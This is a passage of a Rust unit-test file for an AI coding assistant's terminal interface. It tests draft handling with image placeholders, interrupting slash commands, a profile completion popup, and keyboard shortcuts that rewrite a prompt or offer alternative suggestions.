            text: "what is this".into(),
            images: vec![image(1)],
        }));
    assert!(
        f.screen()
            .iter()
            .any(|row| row.contains("› what is this [Image #1]")),
        "{:?}",
        f.screen()
    );
    f.key(KeyCode::Enter);
    assert_eq!(
        f.ops(),
        [Op::UserTurn {
            text: "what is this [Image #1]".into(),
            images: vec![image(1)],
        }]
    );
    f.type_text("also ");
    f.app.composer.attach(image(2));
    f.app
        .event(EventMsg::TurnRefused(viy_protocol::TurnRefusedEvent {
            text: "what is this [Image #1]".into(),
            images: vec![image(1)],
            message: "no pod is ready".into(),
        }));
    assert_eq!(
        f.app.composer.text(),
        "what is this [Image #1]\nalso [Image #2]"
    );
    assert_eq!(f.app.composer.images(), vec![image(1), image(2)]);
    f.key(KeyCode::Enter);
    assert_eq!(
        f.ops(),
        [Op::UserTurn {
            text: "what is this [Image #1]\nalso [Image #2]".into(),
            images: vec![image(1), image(2)],
        }]
    );
    // Ctrl-C with a draft, and nothing running, empties the box, its
    // images too.
    let mut f = fixture(50, 8);
    f.app
        .event(EventMsg::InputPrefill(viy_protocol::InputPrefillEvent {
            text: String::new(),
            images: vec![image(3)],
        }));
    f.ctrl('c');
    assert!(f.app.composer.images().is_empty());
}

/// A slash command running (`/profile add`'s sign-in, kb d208) is stopped
/// by Esc and by Ctrl-C, as a turn is; once it has ended, Esc is idle again.
#[test]
fn esc_and_ctrl_c_stop_a_command_running() {
    let mut f = fixture(60, 10);
    f.type_text("/profile add me@x.com");
    f.key(KeyCode::Enter);
    assert_eq!(
        f.ops(),
        [Op::Command {
            text: "/profile add me@x.com".into()
        }]
    );
    f.key(KeyCode::Esc);
    assert_eq!(f.ops(), [Op::Interrupt]);
    f.ctrl('c');
    assert_eq!(f.ops(), [Op::Interrupt]);
    f.app.event(EventMsg::CommandComplete(
        viy_protocol::CommandCompleteEvent {
            command: "/profile add me@x.com".into(),
        },
    ));
    f.key(KeyCode::Esc);
    assert_eq!(f.ops(), []);
    assert!(f.app.idle());
}

/// The popup's `/profile` values are those of the backend the footer was
/// last told of (kb d208).
#[test]
fn the_profile_popup_follows_the_chats_backend() {
    let mut f = fixture(60, 10);
    f.app
        .completion_values(|command, backend| match (command, backend) {
            ("profile", Some("claude")) => vec!["me@c.com".into(), "add ".into()],
            _ => Vec::new(),
        });
    let route = |backend: Option<&str>| {
        EventMsg::EffortChanged(viy_protocol::EffortChangedEvent {
            effort: "high".into(),
            backend: backend.map(Into::into),
            profile: backend.map(|_| "me@c.com".into()),
            model: backend.map(|_| "opus".into()),
        })
    };
    f.type_text("/profile ");
    assert!(f.app.composer.popup().is_empty(), "on the pod");
    f.app.event(route(Some("claude")));
    let labels: Vec<String> = f
        .app
        .composer
        .popup()
        .into_iter()
        .map(|c| c.label)
        .collect();
    assert_eq!(labels, ["me@c.com", "add"]);
    f.app.event(route(None));
    assert!(f.app.composer.popup().is_empty());
}

fn alt_e(f: &mut Fixture) {
    f.clock += Duration::from_millis(50);
    f.input(Input::Key(KeyEvent::new(
        KeyCode::Char('e'),
        KeyModifiers::ALT,
    )));
}

fn rewritten(request_id: u64, text: &str) -> EventMsg {
    EventMsg::PromptEnhanced(PromptEnhancedEvent {
        request_id,
        outcome: EnhanceOutcome::Enhanced { text: text.into() },
    })
}

fn asks(request_id: u64, text: &str) -> Op {
    Op::EnhancePrompt {
        request_id,
        text: text.into(),
        rethink: false,
    }
}

/// Alt+E asks for the rewrite, which takes the draft's place and is sent
/// only by Enter; Alt+E at it brings the user's text back, and from there
/// asks again.
#[test]
fn alt_e_rewrites_the_draft_and_again_brings_it_back() {
    let mut f = fixture(80, 8);
    f.type_text("fix taht");
    alt_e(&mut f);
    assert_eq!(f.ops(), [asks(1, "fix taht")]);
    let screen = f.screen();
    assert!(
        screen
            .last()
            .unwrap()
            .contains("rewriting your text (Esc stops)"),
        "{screen:?}"
    );
    // A second press while it runs asks nothing more.
    alt_e(&mut f);
    f.app.event(rewritten(1, "Fix parser.rs"));
    assert_eq!(f.app.composer.text(), "Fix parser.rs");
    assert_eq!(f.ops(), []);
    let screen = f.screen();
    assert!(
        screen.last().unwrap().contains("Alt+E: back to yours"),
        "{screen:?}"
    );
    alt_e(&mut f);
    assert_eq!(f.app.composer.text(), "fix taht");
    assert_eq!(f.ops(), []);
    alt_e(&mut f);
    assert_eq!(f.ops(), [asks(2, "fix taht")]);
    f.app.event(rewritten(2, "Fix parser.rs"));
    f.key(KeyCode::Enter);
    assert_eq!(
        f.ops(),
        [Op::UserTurn {
            text: "Fix parser.rs".into(),
            images: Vec::new(),
        }]
    );
}

/// What is typed while the rewrite runs is never replaced: an edit stops
/// it, and one that had already come is dropped.
#[test]
fn an_edit_or_enter_stops_the_rewrite() {
    let mut f = fixture(80, 8);
    f.type_text("fix");
    alt_e(&mut f);
    f.input(Input::Paste(" it".into()));
    assert_eq!(
        f.ops(),
        [asks(1, "fix"), Op::CancelEnhance { request_id: 1 }]
    );
    f.app.event(rewritten(1, "Fix parser.rs"));
    assert_eq!(f.app.composer.text(), "fix it");
    // Moving the cursor is no edit; Enter sends what was typed.
    alt_e(&mut f);
    f.input(Input::Key(KeyEvent::new(KeyCode::Left, KeyModifiers::NONE)));
    assert_eq!(f.ops(), [asks(2, "fix it")]);
    f.clock += Duration::from_secs(1);
    f.app.on_input(
        Input::Key(KeyEvent::new(KeyCode::Enter, KeyModifiers::NONE)),
        &mut f.term,
    );
    let ops = f.ops();
    assert!(ops.contains(&Op::CancelEnhance { request_id: 2 }));
    assert!(ops.contains(&Op::UserTurn {
        text: "fix it".into(),
        images: Vec::new(),
    }));
}

/// Esc and Ctrl-C stop the rewrite and keep the draft.
#[test]
fn esc_and_ctrl_c_stop_the_rewrite_and_keep_the_draft() {
    let mut f = fixture(80, 8);
    f.type_text("fix it");
    alt_e(&mut f);
    f.key(KeyCode::Esc);
    alt_e(&mut f);
    f.ctrl('c');
    assert_eq!(
        f.ops(),
        [
            asks(1, "fix it"),
            Op::CancelEnhance { request_id: 1 },
            asks(2, "fix it"),
            Op::CancelEnhance { request_id: 2 },
        ]
    );
    assert_eq!(f.app.composer.text(), "fix it");
}

/// A shell command, a slash command, an empty box and a draft typed while
/// a turn runs are left as they are, and the footer says so.
#[test]
fn alt_e_leaves_commands_and_a_running_turn_alone() {
    let mut f = fixture(80, 8);
    for typed in ["", "!ls", "/mode yolo"] {
        f.type_text(typed);
        alt_e(&mut f);
        assert_eq!(f.ops(), [], "{typed}");
        f.app.composer.clear();
    }
    f.app.event(started("go"));
    f.type_text("and then");
    alt_e(&mut f);
    assert_eq!(f.ops(), []);
    let screen = f.screen();
    assert!(
        screen
            .last()
            .unwrap()
            .contains("Alt+E works once the turn has ended"),
        "{screen:?}"
    );
}

/// The draft's images stay with it; a rewrite that lost or swapped a
/// placeholder is not used. A failure is said in the transcript.
#[test]
fn a_rewrite_keeps_the_images_or_is_not_used() {
    let image = |n: u8| ImageInput::DataUrl {
        url: format!("data:image/png;base64,{n}"),
    };
    let mut f = fixture(80, 8);
    let draft = "is [Image #1] like [Image #2]";
    f.app.composer.set_draft(draft, vec![image(1), image(2)]);
    alt_e(&mut f);
    f.app.event(rewritten(1, "Is [Image #2] like [Image #1]?"));
    assert_eq!(f.app.composer.text(), draft);
    alt_e(&mut f);
    f.app
        .event(rewritten(2, "Does [Image #1] look like [Image #2]?"));
    assert_eq!(
        f.app.composer.text(),
        "Does [Image #1] look like [Image #2]?"
    );
    assert_eq!(f.app.composer.images(), [image(1), image(2)]);
    alt_e(&mut f);
    assert_eq!(f.app.composer.images(), [image(1), image(2)]);
    alt_e(&mut f);
    f.app.event(EventMsg::PromptEnhanced(PromptEnhancedEvent {
        request_id: 3,
        outcome: EnhanceOutcome::Failed {
            message: "not enhanced: no pod is running".into(),
        },
    }));
    assert_eq!(f.app.composer.text(), draft);
    assert!(
        f.screen()
            .iter()
            .any(|row| row.contains("not enhanced: no pod is running"))
    );
}

fn alt_r(f: &mut Fixture) {
    f.press(KeyEvent::new(KeyCode::Char('r'), KeyModifiers::ALT));
}

fn looks(request_id: u64, text: &str) -> Op {
    Op::EnhancePrompt {
        request_id,
        text: text.into(),
        rethink: true,
    }
}

/// The second look at `request_id`: a better idea, then the user's.
fn second_look(request_id: u64, better: &str, theirs: &str) -> EventMsg {
    let option = |title: &str, text: &str| Suggestion {
        title: title.into(),
        why: "because".into(),
        text: text.into(),
    };
    EventMsg::PromptEnhanced(PromptEnhancedEvent {
        request_id,
        outcome: EnhanceOutcome::Advice {
            verdict: "It treats the symptom.".into(),
            options: vec![option("Better", better), option("Yours", theirs)],
        },
    })
}

fn turn_of(text: &str) -> Op {
    Op::UserTurn {
        text: text.into(),
        images: Vec::new(),
    }
}

/// Alt+R shows what the model makes of the draft; Enter puts the chosen
/// option in the box and sends nothing, a second Enter right behind it
/// neither; Alt+E brings the user's text back, and Alt+R there opens the
/// same second look without asking again.
#[test]
fn alt_r_offers_a_better_idea_that_enter_only_puts_in_the_box() {
    let mut f = fixture(80, 20);
    f.type_text("add redis");
    alt_r(&mut f);
    assert_eq!(f.ops(), [looks(1, "add redis")]);
    f.app.event(EventMsg::EnhanceProgress(EnhanceProgressEvent {
        request_id: 1,
        looked: "read report.py".into(),
    }));
    let footer = f.screen().pop().unwrap();
    assert!(footer.contains("thinking it over"), "{footer}");
    assert!(footer.contains("read report.py (Esc stops)"), "{footer}");

    f.app.event(second_look(1, "load users once", "add redis"));
    let screen = f.screen().join("\n");
    assert!(screen.contains("It treats the symptom."), "{screen}");
    assert!(screen.contains("› 1. Better"), "{screen}");
    assert_eq!(f.app.composer.text(), "add redis");
    f.clock += Duration::from_secs(1);
    f.key(KeyCode::Enter);
    assert_eq!(f.app.composer.text(), "load users once");
    f.key(KeyCode::Enter);
    assert_eq!(f.ops(), []);
    assert!(!f.screen().join("\n").contains("second look"));

    alt_e(&mut f);
    assert_eq!(f.app.composer.text(), "add redis");
    alt_r(&mut f);
    assert!(f.screen().join("\n").contains("second look"));
    assert_eq!(f.ops(), []);
    f.clock += Duration::from_secs(1);
    f.key(KeyCode::Enter);
    f.clock += Duration::from_secs(1);
    f.key(KeyCode::Enter);
    assert_eq!(f.ops(), [turn_of("load users once")]);
}

/// Typing goes on beside it: once the draft is edited, Enter sends the
/// draft, until the list is touched again.
#[test]
fn enter_is_the_users_once_they_edit_the_draft() {
    let mut f = fixture(80, 20);
    f.type_text("add redis");
    alt_r(&mut f);
    f.type_text(" now");
    f.app.event(second_look(1, "load users once", "add redis"));
    let screen = f.screen().join("\n");
    assert!(screen.contains("[Enter] send yours"), "{screen}");
    f.clock += Duration::from_secs(1);
    f.key(KeyCode::Down);
    f.key(KeyCode::Up);
    let screen = f.screen().join("\n");
    assert!(screen.contains("[Enter] use it"), "{screen}");
    f.type_text("!");
    f.clock += Duration::from_secs(1);
    f.key(KeyCode::Enter);
    assert_eq!(f.ops(), [looks(1, "add redis"), turn_of("add redis now!")]);
    // What was sent ends it.
    assert!(!f.screen().join("\n").contains("second look"));
}

/// An Enter meant for the draft as the box comes up sends the draft.
#[test]
fn an_enter_as_the_box_appears_never_picks() {
    let mut f = fixture(80, 20);
    f.type_text("add redis");
    alt_r(&mut f);
    f.app.event(second_look(1, "load users once", "add redis"));
    f.screen();
    f.key(KeyCode::Enter);
    assert_eq!(f.ops(), [looks(1, "add redis"), turn_of("add redis")]);
}

/// Sending while it thinks, and Esc, stop it; Esc at the box closes it and
/// keeps the draft; nothing is asked for a command or during a turn.
#[test]
fn esc_and_sending_end_a_second_look() {
    let mut f = fixture(80, 20);
    alt_r(&mut f);
    f.key(KeyCode::Esc);
    f.type_text("fix it");
    alt_r(&mut f);
    f.app.event(second_look(2, "fix parser.rs", "fix it"));
    f.screen();
    f.key(KeyCode::Esc);
    assert!(!f.screen().join("\n").contains("second look"));
    assert_eq!(f.app.composer.text(), "fix it");
    f.type_text("!");
    alt_r(&mut f);
    f.clock += Duration::from_secs(1);
    f.key(KeyCode::Enter);
    let stop = |request_id| Op::CancelEnhance { request_id };
    assert_eq!(
        f.ops(),
        [
            looks(1, ""),
            stop(1),
            looks(2, "fix it"),
            looks(3, "fix it!"),
            stop(3),
            turn_of("fix it!"),
        ]
    );
    f.app.event(started("fix it!"));
    f.type_text("and then");
    alt_r(&mut f);
    f.app.composer.clear();
    f.type_text("/mode yolo");
    alt_r(&mut f);
    assert_eq!(f.ops(), []);
}

/// An option that needs none of the draft's images goes in without them,
/// and Alt+E brings text and images back.
#[test]
fn a_better_idea_may_leave_the_images_out() {
    let image = ImageInput::DataUrl {
        url: "data:image/png;base64,1".into(),
    };
    let mut f = fixture(80, 20);
    f.app
        .composer
        .set_draft("match [Image #1]", vec![image.clone()]);
    alt_r(&mut f);
    f.app
        .event(second_look(1, "fix the css first", "match [Image #1]"));
    f.screen();
    f.clock += Duration::from_secs(1);
    f.key(KeyCode::Enter);
    assert_eq!(f.app.composer.text(), "fix the css first");
    assert_eq!(f.app.composer.images(), []);
    alt_e(&mut f);
    assert_eq!(f.app.composer.text(), "match [Image #1]");
    assert_eq!(f.app.composer.images(), [image]);
}
